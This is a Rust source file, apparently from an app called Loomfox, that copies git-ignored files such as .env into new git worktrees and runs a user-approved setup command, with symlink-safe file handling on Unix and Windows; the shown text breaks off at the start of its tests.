//! What a code project does to each new worktree: files copied in from the main checkout
//! (`copy = [".env"]`) and a command run there (`setup = "npm install"`), both in its
//! `project.toml`.
//!
//! Only the user sets them, from Settings: saving records the values in the app's own state,
//! and a new worktree uses them only while `project.toml` still says the same (an agent can
//! write `project.toml`; it can't make Loomfox run what it wrote). The command also needs the
//! repository trusted ([`crate::git::trusted`]). Copies are plain regular files, never through
//! a symbolic link, never over a file already there, and only ones git ignores, so a secret
//! can't end up in a commit.

use std::path::{Component, Path, PathBuf};

use crate::{Project, fox, git};

const APPROVED_FILE: &str = "approved-setups.toml";

/// A project's setup as its `project.toml` has it.
#[derive(Clone, Debug, Default, PartialEq, Eq)]
pub struct Setup {
    /// The shell command run in each new worktree; empty for none.
    pub command: String,
    /// Paths relative to the repository's top, copied from the main checkout.
    pub copy: Vec<String>,
}

impl Setup {
    pub fn is_empty(&self) -> bool {
        self.command.trim().is_empty() && self.copy.is_empty()
    }
}

/// What a new worktree gets from the setup.
#[derive(Clone, Debug, PartialEq, Eq)]
pub enum Plan {
    /// No setup command.
    Nothing,
    /// Run this in the new worktree.
    Run(String),
    /// There is a command, but the repository isn't trusted.
    Untrusted,
    /// `project.toml` no longer says what the user saved in Settings.
    Changed,
}

/// What happened to one entry of the copy list.
#[derive(Clone, Debug, PartialEq, Eq)]
pub enum Copy {
    Copied,
    /// The main checkout has no such file.
    Missing,
    /// The worktree already has it.
    Exists,
    /// Git doesn't ignore it, so it could be committed.
    NotIgnored,
    /// A symbolic link on the way, not a regular file, or not a path inside the repository.
    Refused(String),
}

impl Copy {
    /// A short line for Settings and the Setup tab.
    pub fn describe(&self) -> String {
        match self {
            Copy::Copied => "copied".into(),
            Copy::Missing => "not in the main checkout".into(),
            Copy::Exists => "already in the worktree".into(),
            Copy::NotIgnored => "git doesn't ignore it, so it isn't copied".into(),
            Copy::Refused(why) => why.clone(),
        }
    }
}

/// The setup in `project`'s `project.toml`.
pub fn configured(project: &Project) -> Setup {
    let table: toml::Table = crate::read_regular(&project.path.join("project.toml"))
        .and_then(|text| text.parse().ok())
        .unwrap_or_default();
    Setup {
        command: table.get("setup").and_then(|value| value.as_str()).unwrap_or_default().trim().to_string(),
        copy: table
            .get("copy")
            .and_then(|value| value.as_array())
            .map(|list| list.iter().filter_map(|item| item.as_str()).map(str::to_string).collect())
            .unwrap_or_default(),
    }
}

/// The largest file copied: a setup file, not a build output.
const MAX_COPY: u64 = 16 * 1024 * 1024;

/// Checks one copy entry: a relative path inside the repository, with no `..`. Returns it
/// trimmed. On Windows also no name Windows would read as something else ([`windows_name_problem`]).
pub fn check_entry(entry: &str) -> Result<String, String> {
    let entry = entry.trim();
    if entry.is_empty() {
        return Err("An empty path.".into());
    }
    let path = Path::new(entry);
    if path.is_absolute() || !path.components().all(|part| matches!(part, Component::Normal(_) | Component::CurDir)) {
        return Err(format!("{entry}: give a path inside the repository, such as .env."));
    }
    if cfg!(windows) {
        for part in path.components() {
            if let Component::Normal(name) = part
                && let Some(why) = windows_name_problem(&name.to_string_lossy())
            {
                return Err(format!("{entry}: {why}."));
            }
        }
    }
    Ok(entry.to_string())
}

/// Why Windows can't take `name` as the plain file or folder name it looks like: a device
/// (`NUL`, `COM1.txt`), a trailing dot or space (dropped), a character it reserves (`:` would
/// name a stream). None when it can.
fn windows_name_problem(name: &str) -> Option<&'static str> {
    if name.chars().any(|c| c.is_control() || matches!(c, '<' | '>' | '"' | '|' | '?' | '*' | ':' | '\\' | '/')) {
        return Some("a name with a character Windows reserves");
    }
    if name.ends_with(['.', ' ']) {
        return Some("a name ending in a dot or space, which Windows drops");
    }
    let stem = name.split('.').next().unwrap_or_default().trim_end().to_ascii_uppercase();
    if name.chars().count() <= 12
        && stem.rsplit_once('~').is_some_and(|(_, n)| !n.is_empty() && n.bytes().all(|b| b.is_ascii_digit()))
    {
        return Some("a short (8.3) name; give the full name");
    }
    let numbered = |prefix: &str| {
        stem.strip_prefix(prefix).is_some_and(|n| n.len() == 1 && n.as_bytes()[0].is_ascii_digit() && n != "0")
    };
    if matches!(stem.as_str(), "CON" | "PRN" | "AUX" | "NUL" | "CONIN$" | "CONOUT$") || numbered("COM") || numbered("LPT")
    {
        return Some("a device name on Windows");
    }
    None
}

/// Reads all of `file`, refusing one over [`MAX_COPY`] (its length is checked first, and the
/// read stops just past the limit in case it grows meanwhile).
fn read_capped(file: &std::fs::File, len: u64, entry: &str) -> Result<Vec<u8>, String> {
    use std::io::Read;
    let too_large = || format!("{entry}: too large to copy (over {} MiB).", MAX_COPY / 1024 / 1024);
    if len > MAX_COPY {
        return Err(too_large());
    }
    let mut bytes = Vec::new();
    file.take(MAX_COPY + 1).read_to_end(&mut bytes).map_err(|error| format!("{entry}: {error}"))?;
    if bytes.len() as u64 > MAX_COPY {
        return Err(too_large());
    }
    Ok(bytes)
}

/// Saves project `id`'s setup from Settings: into its `project.toml`, and as what the user
/// approved.
pub fn save(company: &Path, id: &str, command: &str, copy: &[String]) -> Result<Project, String> {
    let project = Project::open(crate::project::project_dir(company, id)?);
    let copy = copy.iter().map(|entry| check_entry(entry)).collect::<Result<Vec<_>, _>>()?;
    let setup = Setup { command: command.trim().to_string(), copy };
    let file = project.path.join("project.toml");
    fox::set_top_level(&file, "setup", &setup.command)?;
    let list = toml::Value::Array(setup.copy.iter().cloned().map(toml::Value::String).collect());
    fox::set_top_level_value(&file, "copy", list)?;
    approve(&project, &setup)?;
    Ok(Project::open(project.path))
}

/// Whether the setup in `project.toml` is the one the user saved. No setup needs no approval.
pub fn approved(project: &Project) -> bool {
    let setup = configured(project);
    setup.is_empty() || read_approved().iter().any(|(path, saved)| *path == key(project) && *saved == setup)
}

/// What a new worktree of `project` runs.
pub fn plan(project: &Project) -> Plan {
    let setup = configured(project);
    if setup.command.is_empty() {
        return Plan::Nothing;
    }
    if !approved(project) {
        return Plan::Changed;
    }
    match project.repo() {
        Some(repo) if git::trusted(&repo) => Plan::Run(setup.command),
        _ => Plan::Untrusted,
    }
}

/// Copies the project's copy list from the main checkout into the new worktree `dir`, when the
/// user approved it. Each entry with what happened.
pub fn copy_into(project: &Project, dir: &Path) -> Vec<(String, Copy)> {
    let setup = configured(project);
    let Some(repo) = project.repo() else { return Vec::new() };
    if setup.copy.is_empty() || !approved(project) {
        return Vec::new();
    }
    setup.copy.iter().map(|entry| (entry.clone(), copy_one(&repo, dir, entry))).collect()
}

/// What copying each entry would do, without copying: for Settings.
pub fn review(project: &Project) -> Vec<(String, Copy)> {
    let setup = configured(project);
    let Some(repo) = project.repo() else { return Vec::new() };
    setup
        .copy
        .iter()
        .map(|entry| {
            let state = match check_entry(entry).and_then(|entry| source(&repo, &entry)) {
                Err(why) => Copy::Refused(why),
                Ok(None) => Copy::Missing,
                Ok(Some(_)) if !git::ignored(&repo, entry.trim()) => Copy::NotIgnored,
                Ok(Some(_)) => Copy::Copied,
            };
            (entry.clone(), state)
        })
        .collect()
}

fn copy_one(repo: &Path, dir: &Path, entry: &str) -> Copy {
    let entry = match check_entry(entry) {
        Ok(entry) => entry,
        Err(why) => return Copy::Refused(why),
    };
    // Read and written through handles opened one folder at a time without following links
    // ([`held`]), so a link swapped in after any look at the paths can't redirect either side.
    let (bytes, mode) = match held::read(repo, &entry) {
        Ok(Some(found)) => found,
        Ok(None) => return Copy::Missing,
        Err(why) => return Copy::Refused(why),
    };
    if !git::ignored(dir, &entry) {
        return Copy::NotIgnored;
    }
    match held::create(dir, &entry, mode, &bytes) {
        Ok(true) => Copy::Copied,
        Ok(false) => Copy::Exists,
        Err(why) => Copy::Refused(why),
    }
}

/// Files read and made under a root folder through file handles: each folder on the way is
/// opened relative to the one before it and never through a symbolic link (`openat` with
/// `O_NOFOLLOW`), and the file itself is checked on the handle that is read or written. Nothing
/// can lead outside the root, however the paths change meanwhile.
#[cfg(unix)]
mod held {
    use std::ffi::CString;
    use std::io::Write;
    use std::os::fd::{AsRawFd, FromRawFd, OwnedFd};
    use std::os::unix::ffi::OsStrExt;
    use std::path::{Component, Path};

    const LINK: &str = "a symbolic link is on the way";

    fn open_at(dir: &OwnedFd, name: &std::ffi::OsStr, flags: libc::c_int, mode: libc::c_uint) -> std::io::Result<OwnedFd> {
        let name = CString::new(name.as_bytes()).map_err(|_| std::io::Error::from(std::io::ErrorKind::InvalidInput))?;
        // SAFETY: openat with a descriptor we own and a NUL-terminated name; the result is
        // checked before it is wrapped.
        let fd = unsafe { libc::openat(dir.as_raw_fd(), name.as_ptr(), flags | libc::O_CLOEXEC, mode) };
        if fd < 0 {
            return Err(std::io::Error::last_os_error());
        }
        // SAFETY: a fresh descriptor nothing else owns.
        Ok(unsafe { OwnedFd::from_raw_fd(fd) })
    }

    fn open_root(root: &Path) -> std::io::Result<OwnedFd> {
        std::fs::File::open(root).map(OwnedFd::from)
    }

    fn parts(entry: &str) -> Vec<&std::ffi::OsStr> {
        Path::new(entry)
            .components()
            .filter_map(|part| match part {
                Component::Normal(name) => Some(name),
                _ => None,
            })
            .collect()
    }

    fn is_link(error: &std::io::Error) -> bool {
        matches!(error.raw_os_error(), Some(libc::ELOOP) | Some(libc::ENOTDIR))
    }

    /// The file `entry` under `root` and its permission bits: None when it isn't there.
    pub fn read(root: &Path, entry: &str) -> Result<Option<(Vec<u8>, u32)>, String> {
        let parts = parts(entry);
        let Some((name, folders)) = parts.split_last() else { return Err(format!("{entry}: not a file.")) };
        let mut dir = open_root(root).map_err(|error| error.to_string())?;
        for folder in folders {
            dir = match open_at(&dir, folder, libc::O_RDONLY | libc::O_DIRECTORY | libc::O_NOFOLLOW, 0) {
                Ok(next) => next,
                Err(error) if error.kind() == std::io::ErrorKind::NotFound => return Ok(None),
                Err(error) if is_link(&error) => return Err(format!("{entry}: {LINK}.")),
                Err(error) => return Err(format!("{entry}: {error}")),
            };
        }
        // O_NONBLOCK: a pipe put there can't hold the copy up.
        let file = match open_at(&dir, name, libc::O_RDONLY | libc::O_NOFOLLOW | libc::O_NONBLOCK, 0) {
            Ok(file) => std::fs::File::from(file),
            Err(error) if error.kind() == std::io::ErrorKind::NotFound => return Ok(None),
            Err(error) if error.raw_os_error() == Some(libc::ELOOP) => return Err(format!("{entry}: {LINK}.")),
            Err(error) => return Err(format!("{entry}: {error}")),
        };
        let meta = file.metadata().map_err(|error| error.to_string())?;
        if !meta.file_type().is_file() {
            return Err(format!("{entry}: not a regular file."));
        }
        let bytes = super::read_capped(&file, meta.len(), entry)?;
        use std::os::unix::fs::PermissionsExt;
        Ok(Some((bytes, meta.permissions().mode() & 0o777)))
    }

    /// Makes `entry` under `root` with `bytes`, its folders too. False when it was already
    /// there (never overwritten).
    pub fn create(root: &Path, entry: &str, mode: u32, bytes: &[u8]) -> Result<bool, String> {
        let parts = parts(entry);
        let Some((name, folders)) = parts.split_last() else { return Err(format!("{entry}: not a file.")) };
        let mut dir = open_root(root).map_err(|error| error.to_string())?;
        for folder in folders {
            let c = CString::new(folder.as_bytes()).map_err(|_| format!("{entry}: a bad name."))?;
            // SAFETY: mkdirat with a descriptor we own and a NUL-terminated name.
            if unsafe { libc::mkdirat(dir.as_raw_fd(), c.as_ptr(), 0o755) } != 0 {
                let error = std::io::Error::last_os_error();
                if error.kind() != std::io::ErrorKind::AlreadyExists {
                    return Err(format!("{entry}: {error}"));
                }
            }
            dir = match open_at(&dir, folder, libc::O_RDONLY | libc::O_DIRECTORY | libc::O_NOFOLLOW, 0) {
                Ok(next) => next,
                Err(error) if is_link(&error) => return Err(format!("{entry}: {LINK}.")),
                Err(error) => return Err(format!("{entry}: {error}")),
            };
        }
        let flags = libc::O_WRONLY | libc::O_CREAT | libc::O_EXCL | libc::O_NOFOLLOW;
        let file = match open_at(&dir, name, flags, mode as libc::c_uint) {
            Ok(file) => std::fs::File::from(file),
            Err(error) if error.kind() == std::io::ErrorKind::AlreadyExists => return Ok(false),
            Err(error) if error.raw_os_error() == Some(libc::ELOOP) => return Err(format!("{entry}: {LINK}.")),
            Err(error) => return Err(format!("{entry}: {error}")),
        };
        (&file).write_all(bytes).map_err(|error| format!("{entry}: {error}"))?;
        Ok(true)
    }
}

/// The same on Windows: each folder is opened relative to the handle of the one before it
/// (`NtCreateFile` with a root directory handle, so no path is resolved again) and as itself
/// when it is a link or junction (`FILE_OPEN_REPARSE_POINT`). Every handle opened is then
/// checked: one on a reparse point is refused, and so is one whose own name isn't the name
/// asked for (an 8.3 alias such as `CONFIG~1`), so git's ignore check is on the path written.
/// Folders are held without delete sharing, so none can be renamed away mid-walk. A name never
/// holds a separator, a stream (`:`), a device or anything else Windows reads differently.
#[cfg(windows)]
mod held {
    use std::io::Write;
    use std::os::windows::fs::OpenOptionsExt;
    use std::os::windows::io::{AsRawHandle, FromRawHandle, OwnedHandle};
    use std::path::{Component, Path};

    use windows_sys::Wdk::Foundation::OBJECT_ATTRIBUTES;
    use windows_sys::Wdk::Storage::FileSystem::{
        FILE_CREATE, FILE_DIRECTORY_FILE, FILE_NON_DIRECTORY_FILE, FILE_OPEN, FILE_OPEN_IF, FILE_OPEN_REPARSE_POINT,
        FILE_SYNCHRONOUS_IO_NONALERT, NtCreateFile,
    };
    use windows_sys::Win32::Foundation::{HANDLE, LocalFree, OBJ_CASE_INSENSITIVE, RtlNtStatusToDosError, UNICODE_STRING};
    use windows_sys::Win32::Security::Authorization::{
        ConvertStringSecurityDescriptorToSecurityDescriptorW, SDDL_REVISION_1,
    };
    use windows_sys::Win32::Security::PSECURITY_DESCRIPTOR;
    use windows_sys::Win32::Storage::FileSystem::{
        FILE_ADD_FILE, FILE_ADD_SUBDIRECTORY, FILE_ATTRIBUTE_NORMAL, FILE_ATTRIBUTE_READONLY,
        FILE_ATTRIBUTE_REPARSE_POINT, FILE_ATTRIBUTE_TAG_INFO, FILE_FLAG_BACKUP_SEMANTICS, FILE_GENERIC_READ,
        FILE_GENERIC_WRITE, FILE_INFO_BY_HANDLE_CLASS, FILE_LIST_DIRECTORY, FILE_READ_ATTRIBUTES, FILE_SHARE_DELETE,
        FILE_SHARE_READ, FILE_SHARE_WRITE, FILE_TRAVERSE, FileAttributeTagInfo, FileNormalizedNameInfo,
        GetFileInformationByHandleEx, SYNCHRONIZE,
    };
    use windows_sys::Win32::System::IO::IO_STATUS_BLOCK;

    const LINK: &str = "a symbolic link is on the way";
    /// Files may be renamed or deleted by others meanwhile; held folders may not.
    const SHARE_FILE: u32 = FILE_SHARE_READ | FILE_SHARE_WRITE | FILE_SHARE_DELETE;
    const SHARE_FOLDER: u32 = FILE_SHARE_READ | FILE_SHARE_WRITE;
    const WALK: u32 = FILE_LIST_DIRECTORY | FILE_TRAVERSE | FILE_READ_ATTRIBUTES | SYNCHRONIZE;
    const MAKE: u32 = WALK | FILE_ADD_FILE | FILE_ADD_SUBDIRECTORY;
    /// A copied file is its owner's (and the system's) alone, whatever the folder would give
    /// it: a `.env` kept private stays private.
    const OWNER_ONLY: &str = "D:P(A;;FA;;;OW)(A;;FA;;;SY)";

    // NTSTATUS values (ntstatus.h).
    const STATUS_OBJECT_NAME_NOT_FOUND: i32 = 0xC000_0034_u32 as i32;
    const STATUS_OBJECT_PATH_NOT_FOUND: i32 = 0xC000_003A_u32 as i32;
    const STATUS_OBJECT_NAME_COLLISION: i32 = 0xC000_0035_u32 as i32;
    const STATUS_NOT_A_DIRECTORY: i32 = 0xC000_0103_u32 as i32;
    const STATUS_FILE_IS_A_DIRECTORY: i32 = 0xC000_00BA_u32 as i32;

    enum Opened {
        Handle(OwnedHandle),
        Failed(i32),
    }

    /// One open inside the folder `dir` holds, never following a reparse point at `name`.
    struct Open<'a> {
        access: u32,
        share: u32,
        disposition: u32,
        options: u32,
        security: Option<&'a OwnerOnly>,
    }

    impl Open<'_> {
        fn at(&self, dir: &OwnedHandle, name: &[u16]) -> Opened {
            let bytes = (name.len() * 2) as u16;
            let object_name = UNICODE_STRING { Length: bytes, MaximumLength: bytes, Buffer: name.as_ptr().cast_mut() };
            let attributes = OBJECT_ATTRIBUTES {
                Length: size_of::<OBJECT_ATTRIBUTES>() as u32,
                RootDirectory: dir.as_raw_handle() as HANDLE,
                ObjectName: &object_name,
                Attributes: OBJ_CASE_INSENSITIVE,
                SecurityDescriptor: self.security.map_or(std::ptr::null(), |owner_only| owner_only.0.cast_const().cast()),
                SecurityQualityOfService: std::ptr::null(),
            };
            let mut handle: HANDLE = std::ptr::null_mut();
            // SAFETY: IO_STATUS_BLOCK is plain data, valid zeroed.
            let mut status_block: IO_STATUS_BLOCK = unsafe { std::mem::zeroed() };
            // SAFETY: every pointer is to a live local or to a descriptor `self` borrows; `name`
            // outlives the call; the handle is only wrapped when the call succeeded.
            let status = unsafe {
                NtCreateFile(
                    &mut handle,
                    self.access,
                    &attributes,
                    &mut status_block,
                    std::ptr::null(),
                    FILE_ATTRIBUTE_NORMAL,
                    self.share,
                    self.disposition,
                    self.options | FILE_OPEN_REPARSE_POINT | FILE_SYNCHRONOUS_IO_NONALERT,
                    std::ptr::null(),
                    0,
                )
            };
            if status < 0 {
                return Opened::Failed(status);
            }
            // SAFETY: a fresh handle nothing else owns.
            Opened::Handle(unsafe { OwnedHandle::from_raw_handle(handle as _) })
        }
    }

    /// The owner-only security descriptor, freed on drop.
    struct OwnerOnly(PSECURITY_DESCRIPTOR);

    impl OwnerOnly {
        fn new() -> Result<Self, String> {
            let sddl: Vec<u16> = OWNER_ONLY.encode_utf16().chain([0]).collect();
            let mut descriptor: PSECURITY_DESCRIPTOR = std::ptr::null_mut();
            // SAFETY: a NUL-terminated string and a pointer to receive a LocalAlloc'd descriptor.
            let ok = unsafe {
                ConvertStringSecurityDescriptorToSecurityDescriptorW(
                    sddl.as_ptr(),
                    SDDL_REVISION_1,
                    &mut descriptor,
                    std::ptr::null_mut(),
                )
            };
            if ok == 0 { Err(std::io::Error::last_os_error().to_string()) } else { Ok(Self(descriptor)) }
        }
    }

    impl Drop for OwnerOnly {
        fn drop(&mut self) {
            // SAFETY: LocalAlloc'd by the conversion above, freed once.
            unsafe { LocalFree(self.0) };
        }
    }

    fn os_error(status: i32) -> std::io::Error {
        // SAFETY: a pure lookup.
        std::io::Error::from_raw_os_error(unsafe { RtlNtStatusToDosError(status) } as i32)
    }

    /// Fills `buffer` with `class` information about what `handle` holds.
    fn info(handle: &OwnedHandle, class: FILE_INFO_BY_HANDLE_CLASS, buffer: &mut [u64]) -> std::io::Result<()> {
        // SAFETY: `buffer` is writable, 8-byte aligned and as long as the size given.
        let ok = unsafe {
            GetFileInformationByHandleEx(
                handle.as_raw_handle() as HANDLE,
                class,
                buffer.as_mut_ptr().cast(),
                size_of_val(buffer) as u32,
            )
        };
        if ok == 0 { Err(std::io::Error::last_os_error()) } else { Ok(()) }
    }

    /// The attributes of what `handle` holds.
    fn attributes(handle: &OwnedHandle) -> std::io::Result<u32> {
        let mut buffer = [0u64; size_of::<FILE_ATTRIBUTE_TAG_INFO>().div_ceil(8)];
        info(handle, FileAttributeTagInfo, &mut buffer)?;
        // SAFETY: filled as a FILE_ATTRIBUTE_TAG_INFO, which fits and needs no more alignment.
        Ok(unsafe { (*buffer.as_ptr().cast::<FILE_ATTRIBUTE_TAG_INFO>()).FileAttributes })
    }

    /// The last part of the long name the file system has for what `handle` holds.
    fn own_name(handle: &OwnedHandle) -> std::io::Result<Vec<u16>> {
        // FILE_NAME_INFO: a u32 length in bytes, then the path from the volume's root.
        let mut buffer = vec![0u64; (4 + 2 * 32_768) / 8 + 1];
        // Normalized: the long name of every part. FileNameInfo would give back the name as
        // opened, short alias and all.
        info(handle, FileNormalizedNameInfo, &mut buffer)?;
        // SAFETY: the buffer is at least 4 bytes and 8-byte aligned.
        let length = unsafe { *buffer.as_ptr().cast::<u32>() } as usize / 2;
        // SAFETY: the name follows the length, `length` UTF-16 units long, inside the buffer.
        let path = unsafe { std::slice::from_raw_parts(buffer.as_ptr().cast::<u16>().add(2), length) };
        let start = path.iter().rposition(|&unit| unit == u16::from(b'\\')).map_or(0, |at| at + 1);
        Ok(path[start..].to_vec())
    }

    fn same_name(a: &[u16], b: &[u16]) -> bool {
        let upper = |name: &[u16]| String::from_utf16_lossy(name).to_uppercase();
        upper(a) == upper(b)
    }

    /// Refuses a handle on a link or junction (opened as itself, so it led nowhere, but nothing
    /// may be read or made through it), and one reached by a name that isn't its own.
    fn checked(handle: OwnedHandle, name: &[u16], entry: &str) -> Result<OwnedHandle, String> {
        match attributes(&handle) {
            Ok(found) if found & FILE_ATTRIBUTE_REPARSE_POINT != 0 => return Err(format!("{entry}: {LINK}.")),
            Ok(_) => {},
            Err(error) => return Err(format!("{entry}: {error}")),
        }
        match own_name(&handle) {
            Ok(own) if same_name(&own, name) => Ok(handle),
            Ok(own) => Err(format!("{entry}: names {} by another name.", String::from_utf16_lossy(&own))),
            Err(error) => Err(format!("{entry}: {error}")),
        }
    }

    fn open_root(root: &Path, access: u32) -> Result<OwnedHandle, String> {
        std::fs::OpenOptions::new()
            .access_mode(access)
            .share_mode(SHARE_FOLDER)
            .custom_flags(FILE_FLAG_BACKUP_SEMANTICS)
            .open(root)
            .map(OwnedHandle::from)
            .map_err(|error| error.to_string())
    }

    /// The entry's names as UTF-16, each one a plain child name.
    fn parts(entry: &str) -> Result<Vec<Vec<u16>>, String> {
        let mut names = Vec::new();
        for part in Path::new(entry).components() {
            match part {
                Component::CurDir => {},
                Component::Normal(name) => {
                    let name = name.to_str().ok_or_else(|| format!("{entry}: a bad name."))?;
                    if name.len() > 255 {
                        return Err(format!("{entry}: a bad name."));
                    }
                    if let Some(why) = super::windows_name_problem(name) {
                        return Err(format!("{entry}: {why}."));
                    }
                    names.push(name.encode_utf16().collect());
                },
                _ => return Err(format!("{entry}: give a path inside the repository.")),
            }
        }
        Ok(names)
    }

    fn folder(access: u32, disposition: u32) -> Open<'static> {
        Open { access, share: SHARE_FOLDER, disposition, options: FILE_DIRECTORY_FILE, security: None }
    }

    /// The file `entry` under `root` and its permission bits (0o444 when read-only, else
    /// 0o644): None when it isn't there.
    pub fn read(root: &Path, entry: &str) -> Result<Option<(Vec<u8>, u32)>, String> {
        let parts = parts(entry)?;
        let Some((name, folders)) = parts.split_last() else { return Err(format!("{entry}: not a file.")) };
        let mut dir = open_root(root, WALK)?;
        for part in folders {
            dir = match folder(WALK, FILE_OPEN).at(&dir, part) {
                Opened::Handle(next) => checked(next, part, entry)?,
                Opened::Failed(STATUS_OBJECT_NAME_NOT_FOUND | STATUS_OBJECT_PATH_NOT_FOUND) => return Ok(None),
                Opened::Failed(STATUS_NOT_A_DIRECTORY) => return Err(format!("{entry}: {LINK}.")),
                Opened::Failed(status) => return Err(format!("{entry}: {}", os_error(status))),
            };
        }
        let open = Open {
            access: FILE_GENERIC_READ,
            share: SHARE_FILE,
            disposition: FILE_OPEN,
            options: FILE_NON_DIRECTORY_FILE,
            security: None,
        };
        let file = match open.at(&dir, name) {
            Opened::Handle(file) => checked(file, name, entry)?,
            Opened::Failed(STATUS_OBJECT_NAME_NOT_FOUND | STATUS_OBJECT_PATH_NOT_FOUND) => return Ok(None),
            Opened::Failed(STATUS_FILE_IS_A_DIRECTORY) => return Err(format!("{entry}: not a regular file.")),
            Opened::Failed(status) => return Err(format!("{entry}: {}", os_error(status))),
        };
        let found = attributes(&file).map_err(|error| format!("{entry}: {error}"))?;
        let file = std::fs::File::from(file);
        let meta = file.metadata().map_err(|error| error.to_string())?;
        if !meta.file_type().is_file() {
            return Err(format!("{entry}: not a regular file."));
        }
        let bytes = super::read_capped(&file, meta.len(), entry)?;
        Ok(Some((bytes, if found & FILE_ATTRIBUTE_READONLY != 0 { 0o444 } else { 0o644 })))
    }

    /// Makes `entry` under `root` with `bytes`, owner-only, its folders too. False when it was
    /// already there (never overwritten). `mode` has no meaning here.
    pub fn create(root: &Path, entry: &str, _mode: u32, bytes: &[u8]) -> Result<bool, String> {
        let parts = parts(entry)?;
        let Some((name, folders)) = parts.split_last() else { return Err(format!("{entry}: not a file.")) };
        let owner_only = OwnerOnly::new().map_err(|error| format!("{entry}: {error}"))?;
        let mut dir = open_root(root, MAKE)?;
        for part in folders {
            dir = match folder(MAKE, FILE_OPEN_IF).at(&dir, part) {
                Opened::Handle(next) => checked(next, part, entry)?,
                Opened::Failed(STATUS_NOT_A_DIRECTORY) => return Err(format!("{entry}: {LINK}.")),
                Opened::Failed(status) => return Err(format!("{entry}: {}", os_error(status))),
            };
        }
        // FILE_CREATE fails on any name already there, a link included, so nothing is followed.
        // FILE_READ_ATTRIBUTES: the new handle is checked too.
        let open = Open {
            access: FILE_GENERIC_WRITE | FILE_READ_ATTRIBUTES,
            share: SHARE_FILE,
            disposition: FILE_CREATE,
            options: FILE_NON_DIRECTORY_FILE,
            security: Some(&owner_only),
        };
        let file = match open.at(&dir, name) {
            Opened::Handle(file) => std::fs::File::from(checked(file, name, entry)?),
            Opened::Failed(STATUS_OBJECT_NAME_COLLISION) => return Ok(false),
            // A folder or a folder junction already has the name.
            Opened::Failed(STATUS_FILE_IS_A_DIRECTORY) => return Err(format!("{entry}: not a regular file.")),
            Opened::Failed(status) => return Err(format!("{entry}: {}", os_error(status))),
        };
        (&file).write_all(bytes).map_err(|error| format!("{entry}: {error}"))?;
        Ok(true)
    }

    /// Opens `path` (by whatever name it gives) and checks the handle as if `asked` had been
    /// the name used.
    #[cfg(test)]
    pub fn check_opened(path: &Path, asked: &str) -> Result<(), String> {
        let handle = open_root(path, WALK)?;
        let asked: Vec<u16> = asked.encode_utf16().collect();
        checked(handle, &asked, "test").map(drop)
    }

    #[cfg(test)]
    pub fn short_name(path: &Path) -> Option<std::path::PathBuf> {
        use std::os::windows::ffi::{OsStrExt, OsStringExt};
        use windows_sys::Win32::Storage::FileSystem::GetShortPathNameW;
        let long: Vec<u16> = path.as_os_str().encode_wide().chain([0]).collect();
        let mut short = vec![0u16; 32_768];
        // SAFETY: a NUL-terminated path and a writable buffer of the length given.
        let length = unsafe { GetShortPathNameW(long.as_ptr(), short.as_mut_ptr(), short.len() as u32) } as usize;
        (length > 0 && length < short.len())
            .then(|| std::ffi::OsString::from_wide(&short[..length]).into())
            .filter(|short: &std::path::PathBuf| short != path)
    }
}

/// Elsewhere nothing is copied until the same guarantees are written for that system.
#[cfg(not(any(unix, windows)))]
mod held {
    use std::path::Path;

    const UNSUPPORTED: &str = "copying isn't available on this system yet";

    pub fn read(_root: &Path, entry: &str) -> Result<Option<(Vec<u8>, u32)>, String> {
        Err(format!("{entry}: {UNSUPPORTED}."))
    }

    pub fn create(_root: &Path, entry: &str, _mode: u32, _bytes: &[u8]) -> Result<bool, String> {
        Err(format!("{entry}: {UNSUPPORTED}."))
    }
}

/// The entry's file in the main checkout: None when it isn't there; an error when a link is on
/// the way or it isn't a regular file.
fn source(repo: &Path, entry: &str) -> Result<Option<PathBuf>, String> {
    no_links(repo, entry, false)?;
    let from = repo.join(entry);
    match std::fs::symlink_metadata(&from) {
        Err(_) => Ok(None),
        Ok(meta) if meta.file_type().is_file() => Ok(Some(from)),
        Ok(_) => Err(format!("{entry}: not a regular file.")),
    }
}

/// Fails when any part of `entry` under `top` is a symbolic link (missing parts are fine).
/// With `parents_only`, the last part isn't looked at.
fn no_links(top: &Path, entry: &str, parents_only: bool) -> Result<(), String> {
    let parts: Vec<Component> = Path::new(entry).components().collect();
    let mut at = top.to_path_buf();
    let count = if parents_only { parts.len().saturating_sub(1) } else { parts.len() };
    for part in &parts[..count] {
        at.push(part);
        if std::fs::symlink_metadata(&at).is_ok_and(|meta| meta.file_type().is_symlink()) {
            return Err(format!("{entry}: a symbolic link is on the way."));
        }
    }
    Ok(())
}

fn key(project: &Project) -> String {
    project.path.canonicalize().unwrap_or_else(|_| project.path.clone()).to_string_lossy().into_owned()
}

fn approve(project: &Project, setup: &Setup) -> Result<(), String> {
    let file = git::state_file(APPROVED_FILE).ok_or("No folder for Loomfox's settings: set HOME.")?;
    let here = key(project);
    let mut saved: Vec<(String, Setup)> = read_approved().into_iter().filter(|(path, _)| *path != here).collect();
    if !setup.is_empty() {
        saved.push((here, setup.clone()));
    }
    let mut text = String::new();
    for (path, setup) in &saved {
        let copy = toml::Value::Array(setup.copy.iter().cloned().map(toml::Value::String).collect());
        text.push_str(&format!(
            "[[project]]\npath = {}\nsetup = {}\ncopy = {copy}\n\n",
            toml::Value::String(path.clone()),
            toml::Value::String(setup.command.clone()),
        ));
    }
    if let Some(parent) = file.parent() {
        std::fs::create_dir_all(parent).map_err(|error| error.to_string())?;
    }
    crate::write_atomic(&file, text.as_bytes()).map_err(|error| error.to_string())
}

fn read_approved() -> Vec<(String, Setup)> {
    let Some(text) = git::state_file(APPROVED_FILE).and_then(|file| std::fs::read_to_string(file).ok()) else {
        return Vec::new();
    };
    let table: toml::Table = text.parse().unwrap_or_default();
    let projects = table.get("project").and_then(|list| list.as_array()).cloned().unwrap_or_default();
    projects
        .iter()
        .filter_map(|item| {
            let path = item.get("path")?.as_str()?.to_string();
            let command = item.get("setup")?.as_str()?.to_string();
            let copy = item.get("copy")?.as_array()?.iter().filter_map(|entry| entry.as_str().map(str::to_string)).collect();
            Some((path, Setup { command, copy }))
        })
        .collect()
}

#[cfg(test)]
mod tests {
    use super::*;

    fn run(dir: &Path, args: &[&str]) {
        let status = std::process::Command::new("git").current_dir(dir).args(args).status().unwrap();
        assert!(status.success(), "git {args:?}");
    }

    /// A company with a code project `shop` whose `repo/` ignores `.env*` and has a worktree
    /// folder made from it.
    fn fixture() -> (tempfile::TempDir, PathBuf, Project, PathBuf) {
        let dir = tempfile::tempdir().unwrap();
        let company = dir.path().join("co");
        let project_dir = company.join("projects/shop");
        let repo = project_dir.join("repo");
        std::fs::create_dir_all(&repo).unwrap();
